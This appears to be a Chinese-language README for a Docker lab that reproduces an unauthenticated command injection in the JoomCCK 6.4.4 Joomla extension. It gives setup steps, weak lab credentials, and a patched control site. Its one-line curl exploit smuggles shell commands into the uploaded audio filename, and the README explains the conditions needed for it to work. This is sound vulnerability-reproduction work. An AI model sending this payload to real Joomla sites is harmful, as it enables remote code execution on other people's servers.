# JoomCCK 6.4.4 漏洞复现交付（CVE-2026-154683）

本目录是 **CVE-2026-154683**（Joomla 扩展 JoomCCK 1.0–6.4.4 的 Audio 字段未认证 OS 命令注入，
CVSS 9.3 CRITICAL / CWE-78）的可复现环境 + 证据。每条的结论写在 `REPORT-<ID>.md`，本文件只做导航。

## 目录

| 路径 | 说明 |
|---|---|
| `joomcck_6.4.4.tar` | 镜像 tar（1.4GB，`docker load -i` 导入） |
| `MANIFEST.json` | 交付契约（镜像 digest、tar sha256/字节数、CVE 结论、nonce、pcap） |
| `REPORT-CVE-2026-154683.md` | 复现报告（结论 **PASS**，含判定依据、对照、边界） |
| `poc/cve-2026-154683.py` | 可独立运行的 PoC（末行 `REPRO_VERDICT: ...`） |
| `evidence/CVE-2026-154683.pcap` | 96 帧抓包（含本次 nonce 与命令输出回显） |
| `evidence/SHA256SUMS`、`evidence/MAP.tsv` | 证据校验和 / 抓包溯源 |
| `docs/CVE-2026-154683-nvd-candidates.md` | 自动扩展检索（NVD/CVE.org）的候选记录 |

## 镜像

- 导入（tar 校验和以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准，没有伴生 `.tar.sha256`）：
  ```bash
  sha256sum *.tar          # 应为 559d21f37371073063b7e60bbfd75d6b236547f9cbeec40dfc5887d725270083
  stat -c%s *.tar          # 应为 1455107584
  docker load -i *.tar
  docker images            # 查导入后的镜像名：joomcck:6.4.4
  ```
  镜像 tag 为 `joomcck:6.4.4`（构建时也按内部约定打了 `<prefix>/joomcck:6.4.4` 的本地 tag，两者
  digest 相同；`<prefix>` 见 `config.json` 的 `image_prefix`）。镜像 digest：
  `sha256:f8d3efd034e04657eb0f4db1b55ac0435e7f8d3a01fec63beecdd330a0067eb4`。
- 内容：debian:bookworm-slim + apache2 2.4.72 + PHP 8.2.37（mod_php）+ MariaDB 10.11.19 + ffmpeg 5.1.9，
  Joomla 5.4.12 官方完整包，JoomCCK 6.4.4（官方 `com_joomcck_v6.4.4_j4.zip`，**未改动**）与
  JoomCCK 6.4.5（官方包，修复版对照）。数据库随镜像落盘，无需外部 DB。
- 两个站点（同一镜像、两个 Apache 监听）：
  | 容器端口 | DocumentRoot | JoomCCK | 用途 |
  |---|---|---|---|
  | 80 | `/var/www/html` | **6.4.4** | 受害目标（Audio 字段 id=1，section 1，type 1） |
  | 8080 | `/var/www/html-fixed` | **6.4.5** | 修复版对照（同一条请求应被拒） |
- 启动（建议只绑 127.0.0.1；端口可自选）：
  ```bash
  docker run -d --name joomcck-lab -p 127.0.0.1:18180:80 -p 127.0.0.1:18181:8080 joomcck:6.4.4
  docker port joomcck-lab        # 若用 -P，端口每次重新分配，必须用 docker port 现查
  ```
  启动后约 5–10 秒才可用（entrypoint 先起 MariaDB 并等就绪，再起 Apache）。容器内不申请任何特权，
  不需要 `--privileged` / `--network host` / 额外 `--cap-add`。
- 默认凭据（实验用，**弱口令**，请勿原样用于任何对外环境）：
  - Joomla 超级管理员：`admin` / `JoomlaAdmin#2026`（后台 `/administrator/`）
  - 数据库：库 `joomla`（对照站 `joomla_fixed`），用户 `joomla` / `JoomlaLab2026`（仅 127.0.0.1）
  - 站点名：`JoomCCK Lab`（对照站 `JoomCCK Lab (patched 6.4.5)`）

## 一键验证

```bash
# 1) 服务可用（首页 200 + 后台 200）
docker run -d --name joomcck-lab -p 127.0.0.1:18180:80 -p 127.0.0.1:18181:8080 joomcck:6.4.4
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18180/index.php     # 200
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18181/index.php     # 200
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18180/administrator/ # 200

# 2) 未认证命令注入（6.4.4 目标）—— 一条 curl 看效果
curl -s --noproxy '*' \
  "http://127.0.0.1:18180/index.php?option=com_joomcck&task=ajax.field_call&field_id=1&func=onConvert&field=audio" \
  --data-urlencode 'file[upload_name]=0_a";echo HELLO;id;#.mp3'
#   -> {"success":1,"result":1}
curl -s --noproxy '*' http://127.0.0.1:18180/logs/convertion_out.txt
#   -> HELLO
#      uid=33(www-data) gid=33(www-data) groups=33(www-data)

# 3) 修复版对照（6.4.5，同一条请求应被拒、日志不出现输出）
curl -s --noproxy '*' \
  "http://127.0.0.1:18181/index.php?option=com_joomcck&task=ajax.field_call&field_id=1&func=onConvert&field=audio" \
  --data-urlencode 'file[upload_name]=0_a";echo HELLO;id;#.mp3'
#   -> {"success":0,"error":"You don't have permission to access this. ..."}
```

带 nonce 绑定与抓包的严格复现（在交付目录里跑；需要本机 `dumpcap`）：

```bash
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-154683.py --cve CVE-2026-154683 \
    --target http://127.0.0.1:18180 \
    --capture-filter "tcp port 18180 or tcp port 18181" --iface lo \
    --project . --update-manifest
```
PoC 单独运行也可以：`REPRO_NONCE=<你的 nonce> python3 poc/cve-2026-154683.py --target http://127.0.0.1:18180 --control http://127.0.0.1:18181`

## 已知现象（不是坏了）

- 容器启动需要 5–10 秒（MariaDB 先起）；`HEALTHCHECK` 20 秒后才稳定。首访 Joomla 首页可能略慢。
- `/` 返回的是 Joomla 首页（站点名 `JoomCCK Lab`，`<title>Home</title>`）。
- `GET /logs/convertion_out.txt` 在第一次触发前是 **404**；触发后才有内容（这是正常的，证据里
  对照 A 先跑了一次普通文件名，把日志建成了 0 字节文件）。
- 触发请求里的文件名 `0_a";echo <nonce>;id;#.mp3` 故意以 `0_` 开头：JoomCCK 用
  `explode('_', $name)[0]` 作为 `date()` 的时间戳，非数字在 PHP 8 下会 TypeError。
- 转换日志 `/var/www/html/logs/convertion_err.txt` 里会有 ffmpeg 的 “No such file or directory”，
  那是 `-i` 指向被 `"` 截断后的路径（`…/uploads/mp3/1970-01/0_a`）导致的，属于预期。
- `/var/www/html/logs` 与 `/var/www/html/uploads` 是镜像构建时建好的（属主 `www-data`）。
  **没有 `logs/` 目录时 `proc_open()` 会直接失败、漏洞不触发**（详见报告 §2）。
- 两个站点共用同一个 MariaDB 实例（库 `joomla` / `joomla_fixed`）。
- 镜像里没有 JoomCCK **Extended**（独立扩展包）：Register/Drip content/Multi-level select(Extended)
  等兄弟公告不在本环境里。

## 安全声明

- 镜像里的口令（`admin` / `JoomlaAdmin#2026`、DB `JoomlaLab2026`）是**实验弱口令**，没有任何加固。
- 这是一个**故意存在未认证命令注入**的靶场镜像：**严禁**把 80 / 8080 端口暴露到公网或不可信网络；
  建议按上面的命令只绑定 `127.0.0.1`，用完 `docker rm -f joomcck-lab`。
- 默认不要用 `docker run -P`（它会发布到宿主所有接口）。

## 边界：这个环境不展示什么

- 只证明了 JoomCCK **6.4.4 核心包**在 Joomla 5.4.12 + PHP 8.2 + MariaDB、声明过 Audio 字段
  （convert 开启）且存在 `logs/` 目录的站点上可被未认证命令注入；6.4.5 同请求被拒。
- 没有验证 Joomla 4.x 站点、PHP 其它版本、`task=field.call` / `view=elements&layout=field` 入口、
  以及同公告里其它字段类型的方法链（SQL 注入、注册提权、SSRF、信息泄露等）。
- 详见 `REPORT-CVE-2026-154683.md` 的 §2（前置条件）与 §7（没测/边界）。

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-154683 | PASS | 96 | evidence/CVE-2026-154683.pcap | poc/cve-2026-154683.py | REPORT-CVE-2026-154683.md | unauth POST /index.php?option=com_joomcck&task=ajax.field_call&field_id=1&func=onConvert&field=audio with file[upload_name]=0_a";echo <nonce>;id;#.mp3 executed as www-data: /logs/convertion_out.txt now contains the nonce and uid=33(www-data); benign-name control ran nothing and patched 6.4.5 answered '{"success":0,"error":"You don\'t have permission to access th' without executing |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
